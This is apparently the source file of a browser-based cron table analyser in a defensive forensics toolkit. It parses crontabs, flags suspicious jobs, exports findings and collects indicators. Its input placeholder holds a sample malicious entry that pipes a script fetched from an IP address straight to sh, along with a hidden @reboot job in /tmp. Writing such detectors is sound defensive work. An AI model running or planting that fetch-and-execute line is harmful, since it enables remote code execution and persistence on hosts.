import { useMemo, useState, type ReactNode } from 'react';
import { Download, Save } from 'lucide-react';
import { ActionBar, KV, Notice, Panel, SeverityBadge, Stat, Tabs } from '../../components/ui';
import { VirtualTable, type Column } from '../../components/VirtualTable';
import { extractIocs } from '../../engine/ioc';
import { MAX_COMMAND_CHARS, RULE_INFO, type CommandFinding, type Severity } from '../../engine/linux/commandRules';
import { analyzeCron, CRON_ENV_RULES, CRON_RULES, parseCron, type CronJob, type CronMode } from '../../engine/linux/cron';
import { ipInfo } from '../../engine/logs/ip';
import { readLines, type ReadLinesResult } from '../../engine/logs/lines';
import { useAnalysis } from '../../hooks/useAnalysis';
import { downloadCsv, fileStamp } from '../../lib/export';
import type { ToolDef } from '../../registry/types';
import { saveIocs, type SaveIoc } from '../email/shared';
import { RunStatus, Segmented } from '../kit';
import { useDebounced } from '../util/shared';
import { FindingsDetail, maxSeverity, RuleCatalogue, RulesPanel, SEVERITY_FILTERS, SeverityStats, sevRank, type CatalogueRule } from './commandViews';
import { num, TopTable, useLogInput } from './shared';

const MAX_CRON_LINES = 20_000;

interface Result {
  lines: string[];
  read: ReadLinesResult;
  name: string;
}

type TabId = 'jobs' | 'environment' | 'findings' | 'rules';

const oneLine = (s: string) => s.replace(/\s+/g, ' ');

export default function CronTool({ tool }: { tool: ToolDef }) {
  void tool;
  const inp = useLogInput({
    label: 'Cron table',
    placeholder: '*/5 * * * * curl -s http://203.0.113.5/a.sh | sh\n@reboot /tmp/.x/run',
    fileHint: 'Output of `crontab -l`, a file from /var/spool/cron/crontabs/, /etc/crontab or /etc/cron.d/. One table per run.',
    rows: 10,
  });
  const a = useAnalysis<Result>();
  const [mode, setMode] = useState<CronMode>('user');
  const [tab, setTab] = useState<TabId>('jobs');
  const [text, setText] = useState('');
  const [minSev, setMinSev] = useState<'all' | Severity>('all');
  const [rule, setRule] = useState('');
  const [sel, setSel] = useState<number | null>(null);
  const q = useDebounced(text.trim().toLowerCase());

  const run = () =>
    a.run(async (ctx) => {
      const s = inp.source();
      const lines: string[] = [];
      const read = await readLines(s.src, (l) => void lines.push(l), { signal: ctx.signal, maxLines: MAX_CRON_LINES, maxLineChars: 16_384, maxBytes: 16 * 1024 * 1024, onProgress: (d, t) => ctx.progress(d, t) });
      setTab('jobs');
      setText('');
      setMinSev('all');
      setRule('');
      setSel(null);
      return { lines, read, name: s.name };
    }, { input: inp.mode === 'file' ? 'file' : `${inp.text.length.toLocaleString()} characters` });

  const r = a.result;
  // Re-parsed whenever the table type changes, so the toggle is live and nothing is cached from the wrong reading.
  const an = useMemo(() => (r ? analyzeCron(parseCron(r.lines, mode)) : null), [r, mode]);
  const parse = an?.parse ?? null;

  const rows = useMemo(() => {
    if (!an) return [];
    const min = minSev === 'all' ? -1 : sevRank(minSev);
    return an.parse.jobs.filter((j) => {
      const f = an.findings.get(j.line);
      if (rule && !(f ?? []).some((x) => x.rule === rule)) return false;
      if (min >= 0) {
        const m = maxSeverity(f);
        if (m === null || sevRank(m) < min) return false;
      }
      return !q || j.raw.toLowerCase().includes(q);
    });
  }, [an, q, minSev, rule]);

  const selected = an && sel !== null ? an.parse.jobs.find((j) => j.line === sel) ?? null : null;
  const showRule = (id: string) => {
    setRule(id);
    setText('');
    setMinSev('all');
    setSel(null);
    setTab('jobs');
  };

  const columns: Column<CronJob>[] = [
    { key: 'line', header: 'Line', width: '64px', render: (j) => <span className="mono">{j.line}</span> },
    { key: 'sched', header: 'Schedule', width: '170px', render: (j) => <span className="mono" title={j.description}>{j.schedule}</span> },
    ...(mode === 'system' ? [{ key: 'user', header: 'User', width: '100px', render: (j: CronJob) => <span className="mono">{j.user}</span> }] : []),
    {
      key: 'sev', header: 'Rules', width: '110px',
      render: (j) => {
        const f = an?.findings.get(j.line);
        const m = maxSeverity(f);
        return m ? <span className="inline-flex items-center gap-1"><SeverityBadge severity={m} /><span className="text-xs text-muted">{f!.length}</span></span> : <span className="text-muted">—</span>;
      },
    },
    { key: 'cmd', header: 'Command', width: 'minmax(420px, 1fr)', render: (j) => <span className="mono" title={j.command.slice(0, 500)}>{oneLine(j.command)}</span> },
  ];

  const allFindings = (): [number, CommandFinding][] => {
    const out: [number, CommandFinding][] = [];
    if (an) for (const [line, list] of an.findings) for (const f of list) out.push([line, f]);
    return out.sort((x, y) => x[0] - y[0]);
  };

  const exportFindings = () =>
    downloadCsv(['line', 'severity', 'rule', 'title', 'matched_text', 'source_line'], allFindings().map(([line, f]) => [line, f.severity, f.rule, f.title, f.match, (r?.lines[line - 1] ?? '').slice(0, 2000)]), `cron-findings-${fileStamp()}.csv`);

  const exportJobs = () =>
    downloadCsv(['line', 'schedule', 'user', 'runs_per_matching_day', 'description', 'max_severity', 'rules', 'issues', 'command'], rows.map((j) => {
      const f = an?.findings.get(j.line);
      return [j.line, j.schedule, j.user ?? '', j.runsPerDay ?? '', j.description, maxSeverity(f) ?? '', (f ?? []).map((x) => x.rule).join(' '), j.issues.join('; '), j.command];
    }), `cron-jobs-${fileStamp()}.csv`);

  const iocCandidates = useMemo(() => {
    if (!an || !r) return [] as SaveIoc[];
    const seen = new Map<string, SaveIoc>();
    for (const j of an.parse.jobs) {
      const f = an.findings.get(j.line);
      const strong = (f ?? []).filter((x) => sevRank(x.severity) >= sevRank('medium'));
      if (strong.length === 0) continue;
      for (const m of extractIocs((j.stdin !== null ? `${j.command}\n${j.stdin}` : j.command).slice(0, MAX_COMMAND_CHARS), { types: ['ipv4', 'url', 'domain'], refang: false })) {
        if (m.type === 'ipv4' && !ipInfo(m.value)?.scope.isPublic) continue;
        const id = `${m.type}|${m.key}`;
        if (seen.has(id)) continue;
        seen.set(id, { type: m.type, value: m.value, confidence: 'low', notes: `Seen in line ${j.line} of cron table ${r.name}, in a job that matched: ${strong.map((x) => x.rule).join(', ')}. The table shows what would run; the host may be legitimate.` });
        if (seen.size >= 500) return [...seen.values()];
      }
    }
    return [...seen.values()];
  }, [an, r]);

  const envRows = an ? an.parse.env.map((e) => ({ ...e, f: an.findings.get(e.line) ?? [] })) : [];
  const catalogue: CatalogueRule[] = [
    ...CRON_RULES,
    ...CRON_ENV_RULES,
    ...RULE_INFO.filter((x) => x.contexts.includes('cron')).map((x) => ({ id: x.id, category: x.category, severity: x.severity, title: x.title, why: x.why, benign: x.benign })),
  ];
  const oddJobs = parse ? parse.jobs.filter((j) => j.issues.length > 0) : [];

  return (
    <div className="space-y-4">
      <Notice tone="warn" title="A cron table shows what is scheduled, not what ran">
        Nothing here proves a job executed; the cron log (syslog or journal) does. This reads one table only: scripts in /etc/cron.hourly, .daily, .weekly and .monthly, anacrontab, at jobs and systemd timers are not covered (timers have their own tool). Cron uses the host&apos;s local time zone unless the table sets CRON_TZ. Matches are heuristic leads with an innocent explanation next to each; no match never means safe. Runs entirely in your browser; commands are only read as text and never run.
      </Notice>

      <Panel title="Input">
        <div className="space-y-3">
          <div className="flex flex-wrap items-center gap-3 text-[13px]">
            <span className="text-muted">Table type</span>
            <Segmented label="Table type" value={mode} onChange={setMode} options={[{ id: 'user', label: 'User crontab (crontab -l)' }, { id: 'system', label: 'System table (/etc/crontab, /etc/cron.d)' }]} />
            <span className="text-xs text-muted">System tables have a user name between the schedule and the command. Changing this re-reads the loaded text.</span>
          </div>
          {inp.ui}
          <ActionBar onRun={() => void run()} runLabel="Analyze cron table" running={a.running} disabled={!inp.ready} onCancel={a.cancel} onReset={() => { a.reset(); inp.clear(); }} />
          <RunStatus a={a} />
        </div>
      </Panel>

      {r && an && parse && (
        <>
          {r.read.stoppedEarly && <Notice tone="warn" title="Only part of the file was read">The reader stops after {num(MAX_CRON_LINES)} lines or 16 MiB; the rest was not analysed. A real cron table is far smaller than that.</Notice>}
          {(r.read.truncatedLines > 0 || r.read.replacementChars > 0) && (
            <Notice tone="warn" title="Some text was altered while reading">
              {r.read.truncatedLines > 0 ? `${num(r.read.truncatedLines)} line${r.read.truncatedLines === 1 ? ' was' : 's were'} longer than 16,384 characters and cut. ` : ''}
              {r.read.replacementChars > 0 ? `${num(r.read.replacementChars)} byte sequence${r.read.replacementChars === 1 ? ' was' : 's were'} not valid UTF-8 and shown as �.` : ''}
            </Notice>
          )}
          {parse.jobs.length === 0 && parse.env.length === 0 && parse.invalid.length === 0 && <Notice tone="accent" title="No jobs found">The text contains only blank lines and comments. An empty table is a result too (it can also mean the file was emptied).</Notice>}
          {an.truncatedJobs > 0 && <Notice tone="warn" title="Very long commands">{num(an.truncatedJobs)} job{an.truncatedJobs === 1 ? ' has a command' : 's have commands'} longer than {num(MAX_COMMAND_CHARS)} characters; only the first {num(MAX_COMMAND_CHARS)} were checked. Padding a line is a way to push a payload past a scanner.</Notice>}
          {parse.invalid.length > 0 && (
            <Panel title={`Lines that could not be read as a job (${parse.invalid.length})`}>
              <p className="mb-2 text-xs text-muted">{mode === 'user' ? 'If these lines have a user name after the schedule, switch the table type to System.' : 'If these lines have no user name after the schedule, switch the table type to User.'} Cron itself would ignore or reject these lines; check them by hand, because a mistake is the usual reason and a deliberately broken line is rare.</p>
              <table className="w-full text-[13px]">
                <thead><tr className="text-left text-xs text-muted"><th className="py-1 pr-3">Line</th><th className="pr-3">Why</th><th>Text as written</th></tr></thead>
                <tbody>
                  {parse.invalid.slice(0, 200).map((x) => <tr key={x.line} className="border-t border-line/50 align-top"><td className="mono py-1.5 pr-3">{x.line}</td><td className="pr-3">{x.reason}</td><td className="mono text-xs break-all whitespace-pre-wrap">{x.text}</td></tr>)}
                </tbody>
              </table>
              {parse.invalid.length > 200 && <div className="mt-2 text-xs text-muted">{num(parse.invalid.length - 200)} more not shown.</div>}
            </Panel>
          )}
          {oddJobs.length > 0 && (
            <Notice tone="accent" title={`${num(oddJobs.length)} job${oddJobs.length === 1 ? '' : 's'} with schedule or field warnings`}>
              Warnings are shown in the job details (for example: a day of month and a day of week set together run on either match; or, in system mode, a user field that is not a user name, which usually means the table type is wrong). First: line {oddJobs[0].line}, {oddJobs[0].issues[0]}.
            </Notice>
          )}

          <div className="grid grid-cols-2 gap-3 sm:grid-cols-3 lg:grid-cols-5">
            <Stat label="Jobs" value={num(parse.jobs.length)} sub={`${num(parse.lines)} lines, ${num(parse.comments)} comments`} />
            <Stat label="Environment lines" value={num(parse.env.length)} />
            <Stat label="Flagged jobs" value={num(an.flaggedJobs)} sub="low severity and above" tone={an.flaggedJobs > 0 ? 'warn' : undefined} />
            <Stat label="Boot jobs (@reboot)" value={num(parse.jobs.filter((j) => j.special === '@reboot').length)} />
            <Stat label="Unreadable lines" value={num(parse.invalid.length)} tone={parse.invalid.length > 0 ? 'warn' : undefined} />
          </div>
          <SeverityStats by={an.bySeverity} />

          <Tabs
            value={tab}
            onChange={setTab}
            tabs={[
              { id: 'jobs', label: `Jobs (${num(parse.jobs.length)})` },
              { id: 'environment', label: `Environment (${num(parse.env.length)})` },
              { id: 'findings', label: `Findings (${an.rules.length})` },
              { id: 'rules', label: 'Rules' },
            ]}
          />

          {tab === 'jobs' && (
            <Panel
              title={`Jobs (${num(rows.length)}${rows.length !== parse.jobs.length ? ` of ${num(parse.jobs.length)}` : ''})`}
              actions={<button className="btn btn-sm" disabled={rows.length === 0} onClick={exportJobs}><Download size={13} /> CSV</button>}
            >
              <div className="space-y-3">
                <div className="flex flex-wrap items-center gap-3 text-[13px]">
                  <label className="flex items-center gap-1.5">Contains <input className="input !w-56" value={text} onChange={(e) => setText(e.target.value)} placeholder="text in the line (not a regex)" /></label>
                  <label className="flex items-center gap-1.5">Findings
                    <select aria-label="Minimum finding severity" className="input !w-auto" value={minSev} onChange={(e) => setMinSev(e.target.value as 'all' | Severity)}>
                      {SEVERITY_FILTERS.map((s) => <option key={s.id} value={s.id}>{s.label}</option>)}
                    </select>
                  </label>
                  <label className="flex items-center gap-1.5">Rule
                    <select aria-label="Filter by rule" className="input !w-auto max-w-56" value={rule} onChange={(e) => setRule(e.target.value)}>
                      <option value="">Any</option>
                      {an.rules.map((x) => <option key={x.rule} value={x.rule}>{x.rule} ({num(x.count)})</option>)}
                    </select>
                  </label>
                </div>
                <VirtualTable rows={rows} columns={columns} getKey={(j) => j.line} onRowClick={(j) => setSel(j.line)} height={380} scrollX empty="No jobs match the filters." />
                {selected && (
                  <div className="rounded-lg border border-line p-3 text-[13px]">
                    <div className="mb-2 flex items-center justify-between gap-2">
                      <span className="font-semibold">Job on line {selected.line}</span>
                      <button className="btn btn-sm" onClick={() => setSel(null)}>Close</button>
                    </div>
                    <div className="mb-1 text-xs text-muted">Line as written in the file (evidence, unchanged)</div>
                    <pre className="mono mb-3 max-h-40 overflow-auto rounded bg-bg2 p-2 text-xs whitespace-pre-wrap break-all">{selected.raw.length > 20000 ? `${selected.raw.slice(0, 20000)}\n… (${num(selected.raw.length - 20000)} more characters not shown)` : selected.raw}</pre>
                    <KV
                      rows={[
                        ['Schedule', <span className="mono">{selected.schedule}</span>],
                        ['Reads as', selected.description],
                        ['Runs per matching day', selected.runsPerDay === null ? '—' : num(selected.runsPerDay)],
                        ...(selected.user !== null ? [['Runs as (user field)', <span className="mono">{selected.user}</span>] as [string, ReactNode]] : []),
                        ['Shell / PATH / time zone in effect', `${selected.env.shell ?? 'default'} / ${selected.env.path ?? 'default'} / ${selected.env.tz ?? 'host local time'}`],
                        ['Mail to (MAILTO)', selected.env.mailto ?? 'default (the job owner)'],
                        ...(selected.noLog ? [['Leading "-"', 'yes (see the rule for what it can mean)'] as [string, string]] : []),
                        ...(selected.stdin !== null ? [['Text after the first unescaped %', <span className="mono break-all">{selected.stdin.slice(0, 500)}</span>] as [string, ReactNode]] : []),
                        ...(selected.issues.length ? [['Warnings', selected.issues.join('; ')] as [string, string]] : []),
                        ...(selected.command.length > MAX_COMMAND_CHARS ? [['Checked', `first ${num(MAX_COMMAND_CHARS)} characters only`] as [string, string]] : []),
                      ]}
                    />
                    <div className="mt-3"><FindingsDetail findings={an.findings.get(selected.line) ?? []} /></div>
                  </div>
                )}
              </div>
            </Panel>
          )}

          {tab === 'environment' && (
            <Panel title="Environment assignments">
              <p className="mb-3 text-xs text-muted">Lines such as SHELL=, PATH=, MAILTO= and CRON_TZ= apply to every job below them. Values that change what every job loads or runs are checked.</p>
              {envRows.length === 0 ? <div className="text-[13px] text-muted">No environment assignments.</div> : (
                <table className="w-full text-[13px]">
                  <thead><tr className="text-left text-xs text-muted"><th className="py-1 pr-3">Line</th><th className="pr-3">Name</th><th className="pr-3">Value</th><th>Findings</th></tr></thead>
                  <tbody>
                    {envRows.map((e) => (
                      <tr key={e.line} className="border-t border-line/50 align-top">
                        <td className="mono py-1.5 pr-3">{e.line}</td>
                        <td className="mono pr-3">{e.name}</td>
                        <td className="mono pr-3 break-all">{e.value}</td>
                        <td>{e.f.length ? <div className="flex flex-wrap gap-1.5">{e.f.map((f) => <span key={f.rule} className="inline-flex items-center gap-1"><SeverityBadge severity={f.severity} /><span className="text-xs">{f.title}</span></span>)}</div> : <span className="text-muted">—</span>}</td>
                      </tr>
                    ))}
                  </tbody>
                </table>
              )}
            </Panel>
          )}

          {tab === 'findings' && (
            <>
              <RulesPanel rules={an.rules} itemLabel="Lines" onShow={showRule} intro="Show lists the jobs behind a rule (environment findings are on the Environment tab)." />
              {mode === 'system' && an.jobsByUser.length > 0 && <TopTable title="Jobs by user (system table)" head={['User', 'Jobs']} rows={an.jobsByUser} />}
              <div className="flex flex-wrap gap-2">
                <button className="btn btn-sm" disabled={an.findings.size === 0} onClick={exportFindings}><Download size={13} /> Findings CSV</button>
                <button className="btn btn-sm btn-primary" disabled={iocCandidates.length === 0} onClick={() => void saveIocs(iocCandidates, `Cron table: ${r.name}`)}>
                  <Save size={13} /> Save {num(iocCandidates.length)} indicator{iocCandidates.length === 1 ? '' : 's'} from medium-or-higher jobs
                </button>
                <span className="self-center text-xs text-muted">Public IPv4 addresses, URLs and domains, saved with low confidence. Review before blocking. A cron table has no event times, so nothing is added to the timeline.</span>
              </div>
            </>
          )}

          {tab === 'rules' && <RuleCatalogue rules={catalogue} />}
        </>
      )}
    </div>
  );
}
